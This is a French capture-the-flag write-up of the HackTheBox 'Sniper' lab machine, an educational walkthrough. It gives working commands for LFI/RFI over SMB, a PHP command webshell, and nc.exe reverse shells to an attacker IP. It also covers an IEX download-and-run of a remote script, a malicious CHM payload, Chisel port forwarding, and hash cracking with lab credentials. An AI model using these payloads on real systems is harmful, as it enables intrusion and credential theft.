---
description: >-
  Sniper HackTheBox Medium Windows machine writeup covering local file inclusion (LFI), Remote File Inclusion (RFI) [Failed], Remote File Inclusion through SMB Server (net usershare technique) [Success], and Creating a webshell and achieving remote command execution [RCE], with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Sniper HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/211" %}

{% hint style="warning" %}
Skills:

* Local File Inclusion (LFI)
* Remote File Inclusion (RFI) \[Failed]
* Remote File Inclusion through SMB Server (net usershare technique) \[Success]
* Creating a webshell and achieving remote command execution \[RCE]
* Information Leakage \[User Pivoting]
* Playing with Chisel and ScriptBlocks using Invoke-Command
* Creating a malicious CHM file (Out-CHM.ps1) \[Privilege Escalation]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/{FDDC6D48-0A83-472B-97D2-D6A5435D14DB}.png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2481).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.151 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{58A19F4B-5FC2-44C6-8072-DD60D1D58649}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard. (80,135,139,445,49667)

<figure><img src="../../../.gitbook/assets/{A9AC10F6-49A6-48B5-BE8C-704DC359D9E6}.png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,135,139,445,49667 10.10.10.151 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{5C4B5ADC-0CB1-4C63-A2FC-152E99EEA0E7}.png" alt=""><figcaption></figcaption></figure>

### Port 80:

<figure><img src="../../../.gitbook/assets/{A46BCCC8-15D5-4B86-BF5D-77D3D6A3777A}.png" alt=""><figcaption></figcaption></figure>

**Analyse avec `whatweb` :**

Nous avons utilisé `whatweb` pour identifier les technologies utilisées par le serveur web :

{% code overflow="wrap" fullWidth="false" %}
```bash
whatweb 10.10.10.151
http://10.10.10.151 [200 OK] Bootstrap[3.0.0], Country[RESERVED][ZZ], HTML5, HTTPServer[Microsoft-IIS/10.0], IP[10.10.10.151], JQuery[2.1.3], Microsoft-IIS[10.0], PHP[7.3.1], Script, Title[Sniper Co.], X-Powered-By[PHP/7.3.1]
```
{% endcode %}

## **Vulnerability LFI :**

Sur la page de changement de langue, il y avait un paramètre `lang` permettant de charger des fichiers PHP différents selon la langue choisie.

<figure><img src="../../../.gitbook/assets/image (2483).png" alt="" width="366"><figcaption></figcaption></figure>

Nous avons testé avec un fichier système local :

```url
http://10.10.10.151/blog/?lang=\Windows\System32\drivers\etc\hosts
```

* Ce qui nous a permis d'afficher le contenu du fichier `hosts`.

<figure><img src="../../../.gitbook/assets/{CC466D14-D0E1-4C0A-BB7B-AEB791A681CB}.png" alt=""><figcaption></figcaption></figure>

**Tentatives de lecture de fichiers sensibles avec `php://filter` :**

Nous avons tenté d'exploiter le LFI pour lire le fichier `index.php` du serveur web Microsoft IIS situé dans `\inetpub\wwwroot\index.php`, mais l'exploitation via `php://filter` n'a pas fonctionné.

<figure><img src="../../../.gitbook/assets/{AEB894E3-AD72-4E6B-93DA-220BA22330D4}.png" alt="" width="563"><figcaption></figcaption></figure>

```url
php://filter/convet.base64-encode/ressource=\inetpub\wwwroot\index.php
```

<figure><img src="../../../.gitbook/assets/{0D4D16A0-7B64-4E4E-8675-A9F2ADF10280}.png" alt="" width="563"><figcaption></figcaption></figure>

### Remote File Inclusion (RFI) \[Failed]

#### Test de RFI via serveur web distant :

Nous avons tenté de charger un fichier distant via l'URL `?lang=http://10.10.14.3/index.html` en pointant vers notre serveur web local avec Python3.

```bash
python3 -m http.server 80
```

```url
?lang=http://10.10.14.3/index.html
```

mais cela n'a pas fonctionné.

<figure><img src="../../../.gitbook/assets/{264F5A3B-1949-4DF5-A1B7-C15A83A37390}.png" alt="" width="518"><figcaption></figcaption></figure>

## Remote File Inclusion (SMB Server)

**Création d'un serveur SMB:**

Nous avons créé un serveur SMB local à l'aide de `smbserver.py` et partagé le répertoire courant :

```bash
smbserver.py share $(pwd) -smb2support
```

Ensuite, nous avons tenté de charger un fichier à partir du serveur SMB en modifiant le paramètre `lang`

```bash
?lang=\10.10.14.3\share\index.html
```

* Cette fois, le serveur a correctement interprété notre fichier `index.html`, affichant son contenu ("Hello World").

<figure><img src="../../../.gitbook/assets/image (2484).png" alt="" width="563"><figcaption></figcaption></figure>

**Création d'un fichier webshell PHP (`cmd.php)`**

Nous avons créé un fichier `cmd.php` sur notre serveur SMB pour exécuter des commandes à distance via le paramètre `cmd` :

```bash
<?php
echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
?>
```

**Exécution de commandes via SMB**

```bash
\\10.10.14.3\share\cmd.php&cmd=<command>
```

En utilisant l'URL suivante, nous avons exécuté la commande `whoami` :

```bash
\\10.10.14.3\share\cmd.php&cmd=whoami
```

<figure><img src="../../../.gitbook/assets/image (2485).png" alt="" width="563"><figcaption></figcaption></figure>

### Reverse Shell (nc.exe)

**Téléchargement de `nc.exe` pour reverse shell :**\
Nous avons récupéré le binaire `nc.exe` depuis les outils de fuzzing dans `/usr/share/SecLists/Web-Shells/FuzzDB/nc.exe` et l'avons copié dans le répertoire de travail.

```bash
locate nc.exe 
cp /usr/share/SecLists/Web-Shells/FuzzDB/nc.exe .
```

**Écoute sur le port 443 :**\
Nous avons mis en place un listener avec `nc` pour écouter sur le port 443 :

```bash
rlwrap nc -nvlp 443
```

**Exécution du reverse shell via SMB :**\
Nous avons ensuite lancé un reverse shell en pointant le paramètre `cmd` vers notre fichier

```
?lang=\\10.10.14.3\share\cmd.php&cmd=\\10.10.14.3\share\nc.exe -e cmd 10.10.14.3 443
```

Nous avons ainsi obtenu un reverse shell vers notre machine.

<figure><img src="../../../.gitbook/assets/{54444252-CE2B-492D-8A2D-7B143D3AB383}.png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

**Recherche de fichiers sensibles :**\
Nous avons cherché des informations sensibles dans les fichiers PHP et avons trouvé le fichier `db.php` contenant des identifiants pour la base de données :

* Utilisateur : `dbuser`
* Mot de passe : `36mEAhz/B8xQ~2VM`

<figure><img src="../../../.gitbook/assets/image (2486).png" alt=""><figcaption></figcaption></figure>

**Validation des identifiants pour un autre utilisateur :**

<figure><img src="../../../.gitbook/assets/image (2487).png" alt="" width="563"><figcaption></figcaption></figure>

Nous avons découvert un autre utilisateur nommé **Chris** en plus de l'utilisateur **Administrator**. Nous avons utilisé **CrackMapExec** pour valider si les identifiants de `Chris` étaient valides :

```bash
crackmapexec smb 10.10.10.151 -u 'Chris' -p '36mEAhz/B8xQ~2VM'
```

* La connexion a réussi.

<figure><img src="../../../.gitbook/assets/image (2488).png" alt=""><figcaption></figcaption></figure>

**Vérification des privilèges de l'utilisateur "Chris" :**

* Nous avons observé que l'utilisateur `Chris` appartenait au groupe **Remote Management User**, ce qui lui permet de se connecter à distance.

<figure><img src="../../../.gitbook/assets/image (2489).png" alt="" width="563"><figcaption></figcaption></figure>

**Analyse des ports ouverts:**

Le port nécessaire pour la connexion à distance (port 5985, utilisé par WinRM) n'était pas ouvert en externe, mais l'était en interne. Nous avons utilisé `netstat` pour vérifier les ports en écoute sur la machine cible :

```bash
netstat -an | findstr "LISTEN"
```

<figure><img src="../../../.gitbook/assets/image (2490).png" alt="" width="563"><figcaption></figcaption></figure>

## Port Forwarding (5985 WinRm)

### 1. PowerShell

Nous avons lancé PowerShell sur notre machine d'attaque :

```bash
powershell
```

Nous avons récupéré le nom de l'environnement Windows avec la commande `hostname`, et avons constaté que le nom d'hôte était `Sniper`.

```powershell
hostname
```

Ensuite, nous avons créé une variable pour l'utilisateur `Chris` et une autre pour le mot de passe en utilisant `ConvertTo-SecureString` :

```powershell
$user = "Sniper\Chris"
```

```powershell
$password = ConvertTo-SecureString '36mEAhz/B8xQ~2VM' -AsPlainText -Force
```

Puis, nous avons créé un objet `PSCredential` pour pouvoir exécuter des commandes à distance sur la machine cible :

```bash
$cred = New-Object System.Management.Automation.PSCredential($user, $password)
```

**Exécution de commandes à distance :**\
Nous avons utilisé la commande suivante pour exécuter `whoami` à distance et valider l'accès :

```powershell
Invoke-Command -Credential $cred -ComputerName Sniper -ScriptBlock {whoami}
```

* Cela nous a permis de confirmer que nous étions bien connectés en tant que **Chris**.

<figure><img src="../../../.gitbook/assets/{C164E196-15F9-47E9-8181-332E588D62FD}.png" alt=""><figcaption></figcaption></figure>

**Reverse shell :**\
Pour obtenir un accès complet au système, nous avons mis en place un listener sur le port 4444 :

```bash
rlwrap nc -nlvp 4444
```

Ensuite, nous avons exécuté un reverse shell en utilisant `nc.exe` depuis notre serveur SMB :

{% code overflow="wrap" %}
```powershell
Invoke-Command -Credential $cred -ComputerName Sniper -ScriptBlock {\\10.10.14.3\share\nc.exe -e cmd 10.10.14.3 4444
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2491).png" alt="" width="563"><figcaption></figcaption></figure>

### 2. Chisel

{% embed url="https://github.com/jpillora/chisel/releases" %}

**Téléchargement et préparation des fichiers :**\
Nous avons téléchargé les fichiers **Chisel** compressés, à savoir :

* `chisel-linux`
* `chisel-windows.exe`

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_linux_amd64.gz" %}

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_windows_amd64.gz" %}

Après les avoir extraits, nous avons transféré le fichier **Chisel** pour Windows vers la machine cible :

```bash
copy \\10.10.14.3\smb\chisel-windows.exe chisel-windows.exe
```

<figure><img src="../../../.gitbook/assets/image (2493).png" alt=""><figcaption></figcaption></figure>

**Mise en écoute sur la machine attaquante avec Chisel :**\
Nous avons lancé **Chisel** en mode serveur sur la machine attaquante sur le port 8888 :

```bash
./chisel-linux server -p 8888 -reverse
```

Ensuite, sur la machine Windows cible, nous avons exécuté **Chisel** en mode client pour nous connecter à notre machine attaquante et rediriger le port 5985 vers notre machine :

```bash
chisel-windows.exe client 10.10.14.3:8888 R:5985:127.0.0.1:5985
```

<figure><img src="../../../.gitbook/assets/{67FDA5FA-CB70-4448-A6D8-C4DFFDA14342}.png" alt=""><figcaption></figcaption></figure>

**Vérification du port redirigé avec `lsof` :**\
Nous avons vérifié que le port 5985 était bien en écoute après la redirection avec la commande :

<figure><img src="../../../.gitbook/assets/image (2494).png" alt=""><figcaption></figcaption></figure>

**Connexion avec WinRM :**\
Nous avons utilisé **CrackMapExec** pour tester la connexion via **WinRM** sur le port 5985 redirigé :

```bash
crackmapexec winrm 10.10.14.3 -u 'Chris' -p '36mEAhz/B8xQ~2VM'
```

* Nous avons obtenu le symbole **pwned**, confirmant que nous avions réussi à accéder à la machine via WinRM.

<figure><img src="../../../.gitbook/assets/{7D3C96BD-38E1-4A27-ABBD-256E01F7E278}.png" alt=""><figcaption></figcaption></figure>

**Connexion finale avec Evil-WinRM :**\
Enfin, nous avons utilisé **Evil-WinRM** pour obtenir un shell à distance en tant que **Chris** :

```bash
evil-winrm -i 10.10.14.3 -u 'Chris' -p '36mEAhz/B8xQ~2VM'
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{28DB7A19-C223-4B29-9A72-A37E0D642FA8}.png" alt=""><figcaption></figcaption></figure>

**Exploration du répertoire "docs" :**\
Dans la racine de **Windows**, nous avons trouvé un dossier **docs** contenant un fichier `note.txt` avec le message suivant :

<figure><img src="../../../.gitbook/assets/image (2495).png" alt=""><figcaption></figcaption></figure>

> Salut Chris,
>
> Tes compétences en PHP sont vraiment mauvaises. Contacte Yamitenshi pour qu'il t'apprenne à l'utiliser, puis corrige le site car il y a beaucoup de bugs dessus. J'espère aussi que tu as préparé la documentation pour notre nouvelle application. Dépose-la ici quand tu auras terminé.
>
> Cordialement,\
> Sniper CEO.

**Recherche de la documentation dans le système :**\
Nous avons cherché la documentation mentionnée par le CEO et l'avons trouvée dans le répertoire **Downloads** sous le fichier **instructions.chm**.

<figure><img src="../../../.gitbook/assets/image (2496).png" alt="" width="563"><figcaption></figcaption></figure>

### **Création Fichier CHM malveillant :**

Après avoir découvert que le CEO cherchait à consulter des fichiers **CHM** dans le répertoire **docs**, nous avons recherché sur Internet comment créer des fichiers CHM malveillants.

{% embed url="https://github.com/samratashok/nishang/blob/master/Client/Out-CHM.ps1" %}

**Téléchargement de l'outil HTML Help :**\
Nous avons téléchargé **HTML Help** et utilisé un script PowerShell pour créer un fichier CHM malveillant

* [HTML Help](https://archive.org/download/htmlhelp/htmlhelp.exe)

```bash
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Client/Out-CHM.ps1')
```

Puis, nous avons modifié le script pour exécuter une commande malveillante à distance via **nc.exe** :

```bash
Out-CHM -Payload "\\10.10.14.3\smb\nc.exe -e cmd 10.10.14.3 443" -HHCPath "C:\Program Files (x86)\HTML Help Workshop"
```

<figure><img src="../../../.gitbook/assets/{94D63DBE-CA13-43CE-A16C-513DF8654BA6}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{D4FF2C78-CD9D-40A8-9E2F-1A38954D0959}.png" alt="" width="563"><figcaption></figcaption></figure>

**Injection du fichier CHM malveillant dans le répertoire cible :**\
Nous avons configuré un serveur SMB sur notre machine d’attaque pour transférer le fichier malveillant vers la machine Windows cible :

```bash
smbserver.py smbFolder $(pwd) -smb2support -username jordan -password jordan1234
```

**Connexion au partage SMB depuis la machine victime :**\
Depuis la machine Windows cible, nous avons monté le partage SMB et copié le fichier malveillant `doc.chm` :

```powershell
net use x: \\192.168.0.190\smbFolder /user:jordan jordan1234
copy .\doc.chm x:\doc.chm
```

**Mise en écoute pour le reverse shell :**\
Nous avons lancé un listener sur notre machine attaquante, en attente d’une connexion reverse shell :

```bash
rlwrap nc -nlvp 443
```

<figure><img src="../../../.gitbook/assets/image (1033).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1034).png" alt="" width="563"><figcaption></figcaption></figure>

**Problème rencontré :**\
Bien que le fichier CHM ait été consulté, nous n’avons pas reçu de reverse shell. Cependant, nous avons réussi à capturer un **SMB Relay V2** sur notre serveur. Cela nous a fourni un hash d’authentification pour l’utilisateur `Administrator`

<figure><img src="../../../.gitbook/assets/image (1035).png" alt=""><figcaption></figcaption></figure>

#### **Crack du hash de l'administrateur :**

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

`Administrator:butterfly!#1`

<figure><img src="../../../.gitbook/assets/{207D90E0-6246-48CB-B5FF-80F5B9BAC1B2}.png" alt=""><figcaption></figcaption></figure>

#### **Connexion en tant qu’administrateur:**

Avec les identifiants obtenus, nous avons utilisé **Evil-WinRM** pour nous connecter à la machine en tant qu’administrateur :

```bash
evil-winrm -i 10.10.14.3 -u 'Administrator' -p 'butterfly!#1'
```

<figure><img src="../../../.gitbook/assets/{04376DF4-AFFA-473A-8C14-35B3800CE43C}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{9A1DEF2C-6F87-486F-A2BB-88638E7F7E14}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{1755EF50-6634-4549-81C9-9BC735645AD6}.png" alt="" width="521"><figcaption></figcaption></figure>
